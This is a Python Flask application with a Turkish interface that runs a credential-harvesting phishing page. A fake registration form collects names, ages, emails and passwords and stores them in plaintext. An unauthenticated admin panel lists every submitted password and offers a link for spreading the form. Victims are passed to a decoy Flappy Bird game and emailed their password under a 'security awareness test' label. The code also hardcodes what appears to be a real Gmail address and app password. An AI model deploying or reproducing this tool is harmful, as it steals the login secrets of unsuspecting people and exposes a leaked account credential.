from flask import Flask, request, jsonify, render_template_string
import json, os, smtplib, threading
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart

app = Flask(__name__)
DATA_FILE = "kayitlar.json"

# ===== E-POSTA AYARLARI =====
# Gmail kullanıyorsanız: App Password oluşturun (Google Hesabı > Güvenlik > 2FA > App Passwords)
GONDEREN_MAIL = "demirel.turgut.42@gmail.com"   # <-- buraya kendi mailinizi yazın
GONDEREN_SIFRE = "czgm pejm ettp flqz"     # <-- App Password
# ============================

def mail_gonder(alici_mail, ad, soyad, yas, sifre):
    try:
        msg = MIMEMultipart("alternative")
        msg["Subject"] = "⚠️ Güvenlik Uyarısı"
        msg["From"] = GONDEREN_MAIL
        msg["To"] = alici_mail
        html = f"""
        <html><body style="font-family:Arial,sans-serif;background:#f0f4f8;padding:30px;">
        <div style="max-width:500px;margin:0 auto;background:#fff;border-radius:16px;padding:36px;box-shadow:0 4px 24px rgba(0,0,0,0.1);">
          <div style="text-align:center;margin-bottom:24px;">
            <span style="font-size:48px;">🔐</span>
            <h2 style="color:#e53e3e;margin:12px 0 4px;">Güvenlik Uyarısı</h2>
            <p style="color:#888;font-size:13px;">Bu mesajı dikkatlice oku</p>
          </div>
          <div style="background:#fff8f8;border-left:4px solid #e53e3e;border-radius:8px;padding:16px 20px;margin-bottom:20px;">
            <p style="color:#333;font-size:15px;margin:0;line-height:1.7;">
              Merhaba <b>{ad} {soyad}</b>,<br><br>
              Az önce bir forma kişisel bilgilerini ve şifreni girdin. Bu ciddi bir güvenlik riskidir!
              <b>Her yere aynı şifreyi girme.</b> Bilgilerin şu an bir yabancının elinde.
            </p>
          </div>
          <div style="background:#f7fafc;border-radius:10px;padding:18px 20px;margin-bottom:20px;">
            <p style="color:#555;font-size:13px;font-weight:700;text-transform:uppercase;letter-spacing:0.05em;margin:0 0 12px;">Girdiğin Bilgiler:</p>
            <table style="width:100%;border-collapse:collapse;">
              <tr><td style="padding:6px 0;color:#888;font-size:13px;width:90px;">Ad Soyad</td><td style="padding:6px 0;color:#333;font-size:14px;font-weight:600;">{ad} {soyad}</td></tr>
              <tr><td style="padding:6px 0;color:#888;font-size:13px;">Yaş</td><td style="padding:6px 0;color:#333;font-size:14px;font-weight:600;">{yas}</td></tr>
              <tr><td style="padding:6px 0;color:#888;font-size:13px;">E-Posta</td><td style="padding:6px 0;color:#333;font-size:14px;font-weight:600;">{alici_mail}</td></tr>
              <tr style="background:#fff0f0;"><td style="padding:8px;color:#e53e3e;font-size:13px;font-weight:700;border-radius:6px;">Şifre</td><td style="padding:8px;color:#e53e3e;font-size:15px;font-weight:800;font-family:monospace;letter-spacing:0.1em;">{sifre}</td></tr>
            </table>
          </div>
          <div style="background:#fffbea;border:1px solid #f6d860;border-radius:10px;padding:14px 18px;">
            <p style="color:#744210;font-size:13px;margin:0;">
              ⚠️ <b>Uyarı:</b> Eğer bu şifreyi başka yerlerde (Instagram, banka vb.) de kullanıyorsan hemen değiştir!
            </p>
          </div>
          <p style="text-align:center;color:#bbb;font-size:11px;margin-top:24px;">Bu bir güvenlik farkındalık testidir. 🎣</p>
        </div>
        </body></html>
        """
        msg.attach(MIMEText(html, "html"))
        with smtplib.SMTP("smtp.gmail.com", 587) as server:
            server.ehlo()
            server.starttls()
            server.login(GONDEREN_MAIL, GONDEREN_SIFRE)
            server.sendmail(GONDEREN_MAIL, alici_mail, msg.as_string())
        return True
    except Exception as e:
        print(f"Mail gönderilemedi: {e}")
        return False

def load_users():
    if os.path.exists(DATA_FILE):
        with open(DATA_FILE, "r", encoding="utf-8") as f:
            return json.load(f)
    return []

def save_users(users):
    with open(DATA_FILE, "w", encoding="utf-8") as f:
        json.dump(users, f, ensure_ascii=False, indent=2)

FORM_HTML = """
<!DOCTYPE html>
<html lang="tr">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Kayıt Formu</title>
<style>
  * { margin: 0; padding: 0; box-sizing: border-box; }
  body {
    min-height: 100vh;
    background: linear-gradient(135deg, #0f0c29, #302b63, #24243e);
    display: flex; align-items: center; justify-content: center;
    font-family: 'Segoe UI', sans-serif; padding: 20px;
  }
  .card {
    background: rgba(255,255,255,0.06);
    backdrop-filter: blur(20px);
    border: 1px solid rgba(255,255,255,0.12);
    border-radius: 24px;
    padding: 44px 36px;
    width: 100%; max-width: 400px;
    box-shadow: 0 30px 60px rgba(0,0,0,0.6);
  }
  .icon {
    width: 54px; height: 54px;
    background: linear-gradient(135deg, #667eea, #764ba2);
    border-radius: 14px;
    margin: 0 auto 14px;
    display: flex; align-items: center; justify-content: center;
    font-size: 22px;
  }
  h1 { color: #fff; font-size: 20px; text-align: center; margin-bottom: 6px; }
  p { color: rgba(255,255,255,0.45); font-size: 13px; text-align: center; margin-bottom: 28px; }
  label {
    display: block; color: rgba(255,255,255,0.6);
    font-size: 11px; font-weight: 600;
    letter-spacing: 0.08em; text-transform: uppercase;
    margin-bottom: 7px; margin-top: 16px;
  }
  input {
    width: 100%; padding: 13px 15px;
    background: rgba(255,255,255,0.07);
    border: 1px solid rgba(255,255,255,0.12);
    border-radius: 11px; color: #fff; font-size: 15px; outline: none;
    transition: all 0.2s;
  }
  input:focus { border-color: #667eea; background: rgba(102,126,234,0.1); }
  button {
    width: 100%; padding: 14px; margin-top: 22px;
    background: linear-gradient(135deg, #667eea, #764ba2);
    border: none; border-radius: 12px;
    color: #fff; font-size: 15px; font-weight: 700;
    cursor: pointer; letter-spacing: 0.04em;
  }
  button:hover { opacity: 0.9; }
  .error { color: #f87171; font-size: 12px; margin-top: 5px; }
</style>
</head>
<body>
<div class="card">
  <div class="icon">🔐</div>
  <h1>Kayıt Formu</h1>
  <p>Lütfen tüm alanları doldurun</p>
  {% if hata %}
  <div class="error" style="text-align:center; margin-bottom:10px;">{{ hata }}</div>
  {% endif %}
  <form method="POST" action="/gonder">
    <label>Ad</label>
    <input type="text" name="ad" placeholder="Adınız" required>
    <label>Soyad</label>
    <input type="text" name="soyad" placeholder="Soyadınız" required>
    <label>Yaş</label>
    <input type="number" name="yas" placeholder="Yaşınız" min="1" max="120" required>
    <label>E-Posta</label>
    <input type="email" name="eposta" placeholder="ornek@gmail.com" required>
    <label>Şifre</label>
    <input type="password" name="sifre" placeholder="••••••••" required>
    <button type="submit">Gönder →</button>
  </form>
</div>
</body>
</html>
"""

BEYAZ_HTML = """
<!DOCTYPE html>
<html lang="tr">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Flappy Bird</title>
<style>
  * { margin:0; padding:0; box-sizing:border-box; }
  body {
    background: linear-gradient(180deg, #70c5ce 0%, #a8e6cf 100%);
    display: flex; flex-direction: column;
    align-items: center; justify-content: center;
    min-height: 100vh; font-family: 'Segoe UI', sans-serif;
    overflow: hidden;
  }
  canvas { border: 3px solid #2c7a4b; border-radius: 8px; box-shadow: 0 8px 32px rgba(0,0,0,0.3); display:block; }
  #ui { text-align:center; margin-bottom:14px; color:#1a5c2a; }
  #ui h2 { font-size:22px; font-weight:800; }
  #ui p { font-size:13px; opacity:0.8; margin-top:2px; }
  #score-display { font-size:28px; font-weight:900; color:#fff; text-shadow:2px 2px 0 #2c7a4b; margin-bottom:10px; }
</style>
</head>
<body>
<div id="ui">
  <h2>&#x1F426; Flappy Bird</h2>
  <p>Bossluk tusu veya ekrana tikla</p>
</div>
<div id="score-display">0</div>
<canvas id="c" width="360" height="500"></canvas>
<script>
const canvas = document.getElementById('c');
const ctx = canvas.getContext('2d');
const scoreEl = document.getElementById('score-display');
const W = canvas.width, H = canvas.height;
const GRAVITY = 0.45, JUMP = -8, PIPE_W = 52, GAP = 150, PIPE_SPEED = 2.5;
let bird, pipes, score, gameState, animId, frame;
function init() {
  bird = { x:80, y:H/2, vy:0, r:18 };
  pipes = []; score = 0; frame = 0;
  gameState = 'waiting';
  scoreEl.textContent = '0';
  if (animId) cancelAnimationFrame(animId);
  loop();
}
function jump() {
  if (gameState === 'dead') { init(); return; }
  if (gameState === 'waiting') gameState = 'playing';
  bird.vy = JUMP;
}
document.addEventListener('keydown', e => { if (e.code==='Space') { e.preventDefault(); jump(); } });
canvas.addEventListener('click', jump);
canvas.addEventListener('touchstart', e => { e.preventDefault(); jump(); });
function spawnPipe() {
  const top = 60 + Math.random() * (H - GAP - 120);
  pipes.push({ x:W, top, scored:false });
}
function drawBird() {
  ctx.save();
  ctx.translate(bird.x, bird.y);
  const angle = Math.min(Math.max(bird.vy*3,-30),70)*Math.PI/180;
  ctx.rotate(angle);
  ctx.fillStyle='#f7c531'; ctx.beginPath();
  ctx.ellipse(0,0,bird.r,bird.r-4,0,0,Math.PI*2); ctx.fill();
  ctx.strokeStyle='#e6a800'; ctx.lineWidth=2; ctx.stroke();
  ctx.fillStyle='#fff'; ctx.beginPath(); ctx.arc(8,-5,6,0,Math.PI*2); ctx.fill();
  ctx.fillStyle='#222'; ctx.beginPath(); ctx.arc(10,-5,3,0,Math.PI*2); ctx.fill();
  ctx.fillStyle='#f06c00'; ctx.beginPath(); ctx.moveTo(14,-2); ctx.lineTo(24,0); ctx.lineTo(14,4); ctx.closePath(); ctx.fill();
  ctx.fillStyle='#f0a500'; ctx.beginPath(); ctx.ellipse(-2,5,10,6,-0.4,0,Math.PI*2); ctx.fill();
  ctx.restore();
}
function drawPipe(p) {
  const g = ctx.createLinearGradient(p.x,0,p.x+PIPE_W,0);
  g.addColorStop(0,'#4caf50'); g.addColorStop(0.5,'#66bb6a'); g.addColorStop(1,'#388e3c');
  ctx.fillStyle=g;
  ctx.fillRect(p.x,0,PIPE_W,p.top);
  ctx.fillStyle='#388e3c'; ctx.fillRect(p.x-5,p.top-22,PIPE_W+10,22);
  ctx.fillStyle=g; ctx.fillRect(p.x,p.top+GAP,PIPE_W,H-p.top-GAP);
  ctx.fillStyle='#388e3c'; ctx.fillRect(p.x-5,p.top+GAP,PIPE_W+10,22);
}
function drawBg() {
  ctx.fillStyle='#8bc34a'; ctx.fillRect(0,H-30,W,30);
  ctx.fillStyle='#558b2f'; ctx.fillRect(0,H-30,W,5);
  ctx.fillStyle='rgba(255,255,255,0.6)';
  [[60,60],[180,40],[280,70]].forEach(([cx,cy])=>{
    ctx.beginPath(); ctx.arc(cx,cy,22,0,Math.PI*2); ctx.fill();
    ctx.beginPath(); ctx.arc(cx+20,cy-8,16,0,Math.PI*2); ctx.fill();
    ctx.beginPath(); ctx.arc(cx+38,cy,18,0,Math.PI*2); ctx.fill();
  });
}
function drawOverlay() {
  ctx.fillStyle='rgba(0,0,0,0.45)'; ctx.fillRect(0,0,W,H);
  ctx.fillStyle='#fff'; ctx.textAlign='center';
  if (gameState==='waiting') {
    ctx.font='bold 28px Segoe UI'; ctx.fillText('Flappy Bird',W/2,H/2-30);
    ctx.font='16px Segoe UI'; ctx.fillText('Baslamak icin tikla!',W/2,H/2+10);
  } else if (gameState==='dead') {
    ctx.font='bold 30px Segoe UI'; ctx.fillText('Oldun!',W/2,H/2-50);
    ctx.font='bold 22px Segoe UI'; ctx.fillStyle='#f7c531';
    ctx.fillText('Skor: '+score,W/2,H/2-10);
    ctx.fillStyle='#fff'; ctx.font='16px Segoe UI';
    ctx.fillText('Tekrar oynamak icin tikla',W/2,H/2+30);
  }
}
function loop() {
  ctx.clearRect(0,0,W,H); drawBg();
  if (gameState==='playing') {
    bird.vy+=GRAVITY; bird.y+=bird.vy;
    if (frame%90===0) spawnPipe(); frame++;
    pipes.forEach(p=>{
      p.x-=PIPE_SPEED;
      if (!p.scored && p.x+PIPE_W<bird.x) { p.scored=true; score++; scoreEl.textContent=score; }
    });
    pipes=pipes.filter(p=>p.x+PIPE_W>0);
    const hit=pipes.some(p=>
      bird.x+bird.r-8>p.x && bird.x-bird.r+8<p.x+PIPE_W &&
      (bird.y-bird.r+4<p.top || bird.y+bird.r-4>p.top+GAP)
    );
    if (hit||bird.y+bird.r>H-30||bird.y-bird.r<0) gameState='dead';
  }
  pipes.forEach(drawPipe); drawBird();
  if (gameState!=='playing') drawOverlay();
  animId=requestAnimationFrame(loop);
}
init();
</script>
</body>
</html>
"""

ADMIN_HTML = """
<!DOCTYPE html>
<html lang="tr">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Admin Paneli</title>
<style>
  * { margin: 0; padding: 0; box-sizing: border-box; }
  body { background: #08080f; font-family: 'Segoe UI', sans-serif; color: #fff; padding: 28px 20px; }
  .container { max-width: 900px; margin: 0 auto; }
  .header { display: flex; align-items: center; gap: 12px; margin-bottom: 28px; }
  .icon { width: 42px; height: 42px; background: linear-gradient(135deg,#667eea,#764ba2); border-radius: 12px; display:flex; align-items:center; justify-content:center; font-size:18px; }
  h1 { font-size: 20px; font-weight: 800; }
  .sub { color: rgba(255,255,255,0.35); font-size: 12px; margin-top:2px; }
  .link-box { background: rgba(102,126,234,0.08); border: 1px solid rgba(102,126,234,0.25); border-radius: 16px; padding: 18px 22px; margin-bottom: 22px; }
  .link-label { font-size:11px; color:rgba(255,255,255,0.4); text-transform:uppercase; letter-spacing:0.08em; margin-bottom:10px; }
  .link-url { font-family:monospace; font-size:13px; color:#a78bfa; word-break:break-all; }
  .stats { display:flex; gap:12px; margin-bottom:22px; flex-wrap:wrap; }
  .stat { background:rgba(255,255,255,0.04); border:1px solid rgba(255,255,255,0.07); border-radius:14px; padding:16px 22px; min-width:120px; }
  .stat-icon { font-size:22px; margin-bottom:2px; }
  .stat-val { font-size:26px; font-weight:800; }
  .stat-label { font-size:11px; color:rgba(255,255,255,0.35); }
  .empty { text-align:center; padding:60px 32px; background:rgba(255,255,255,0.02); border:1px dashed rgba(255,255,255,0.08); border-radius:20px; color:rgba(255,255,255,0.25); }
  .empty-icon { font-size:44px; margin-bottom:12px; }
  .card { background:rgba(255,255,255,0.04); border:1px solid rgba(255,255,255,0.07); border-radius:16px; padding:18px 22px; display:flex; align-items:center; gap:18px; flex-wrap:wrap; margin-bottom:10px; }
  .avatar { width:42px; height:42px; border-radius:50%; display:flex; align-items:center; justify-content:center; font-size:16px; font-weight:800; flex-shrink:0; }
  .name { font-weight:700; font-size:15px; }
  .date { color:rgba(255,255,255,0.35); font-size:11px; margin-top:2px; }
  .field-label { font-size:10px; color:rgba(255,255,255,0.3); text-transform:uppercase; letter-spacing:0.06em; }
  .field-val { font-size:15px; font-weight:700; }
  .badge { padding:4px 10px; background:rgba(74,222,128,0.12); border:1px solid rgba(74,222,128,0.25); border-radius:20px; font-size:11px; color:#4ade80; font-weight:600; }
  .btn-sil { background:rgba(239,68,68,0.08); border:1px solid rgba(239,68,68,0.25); border-radius:10px; padding:8px 16px; color:#f87171; cursor:pointer; font-size:13px; font-weight:600; text-decoration:none; display:inline-block; margin-top:12px; }
</style>
</head>
<body>
<div class="container">
  <div class="header">
    <div class="icon">⚡</div>
    <div>
      <div><h1>Admin Paneli</h1></div>
      <div class="sub">Gelen kayıtları buradan görüntüleyin</div>
    </div>
  </div>

  <div class="link-box">
    <div class="link-label">📎 Form Linki — Bu linki paylaşın</div>
    <div class="link-url">http://localhost:5000/turgutoyun</div>
  </div>

  <div class="stats">
    <div class="stat">
      <div class="stat-icon">👥</div>
      <div class="stat-val" style="color:#667eea">{{ users|length }}</div>
      <div class="stat-label">Toplam</div>
    </div>
    {% if users %}
    <a href="/sil-hepsi" class="btn-sil" onclick="return confirm('Tüm kayıtlar silinsin mi?')">🗑️ Tümünü Sil</a>
    {% endif %}
  </div>

  {% if not users %}
  <div class="empty">
    <div class="empty-icon">📭</div>
    <div style="font-size:16px;font-weight:600;">Henüz kayıt yok</div>
    <div style="font-size:13px;margin-top:6px;"><a href="/turgutoyun" style="color:#667eea;">Formu açmak için tıklayın</a></div>
  </div>
  {% else %}
  {% for user in users|reverse %}
  <div class="card">
    <div class="avatar" style="background:hsl({{ loop.index * 53 % 360 }},55%,55%)">
      {{ user.ad[0]|upper }}
    </div>
    <div style="flex:1;min-width:140px;">
      <div class="name">{{ user.ad }} {{ user.soyad }}</div>
      <div class="date">{{ user.tarih }}</div>
    </div>
    <div style="display:flex;gap:20px;flex-wrap:wrap;">
      <div>
        <div class="field-label">Yaş</div>
        <div class="field-val" style="color:#a78bfa">{{ user.yas }}</div>
      </div>
      <div>
        <div class="field-label">E-Posta</div>
        <div class="field-val" style="color:#34d399;font-size:13px">{{ user.eposta }}</div>
      </div>
      <div>
        <div class="field-label">Şifre</div>
        <div class="field-val" style="color:#fbbf24;font-family:monospace">{{ user.sifre }}</div>
      </div>
    </div>
    <div class="badge">#{{ loop.revindex }}</div>
  </div>
  {% endfor %}
  {% endif %}
</div>
</body>
</html>
"""

@app.route("/")
def index():
    return render_template_string(ADMIN_HTML, users=load_users())

@app.route("/turgutoyun")
def form():
    return render_template_string(FORM_HTML, hata=None)

@app.route("/gonder", methods=["POST"])
def gonder():
    from datetime import datetime
    ad = request.form.get("ad", "").strip()
    soyad = request.form.get("soyad", "").strip()
    yas = request.form.get("yas", "").strip()
    eposta = request.form.get("eposta", "").strip()
    sifre = request.form.get("sifre", "").strip()

    if not all([ad, soyad, yas, eposta, sifre]):
        return render_template_string(FORM_HTML, hata="Lütfen tüm alanları doldurun.")

    users = load_users()
    users.append({
        "ad": ad,
        "soyad": soyad,
        "yas": yas,
        "eposta": eposta,
        "sifre": sifre,
        "tarih": datetime.now().strftime("%d.%m.%Y %H:%M:%S")
    })
    save_users(users)
    t = threading.Thread(target=mail_gonder, args=(eposta, ad, soyad, yas, sifre))
    t.daemon = True
    t.start()
    return render_template_string(BEYAZ_HTML)

@app.route("/sil-hepsi")
def sil_hepsi():
    save_users([])
    from flask import redirect
    return redirect("/")

if __name__ == "__main__":
    print("=" * 45)
    print("  ⚡ Admin Paneli : http://localhost:5000")
    print("  📎 Form Linki  : http://localhost:5000/turgutoyun")
    print("=" * 45)
    app.run(debug=True, port=5000)
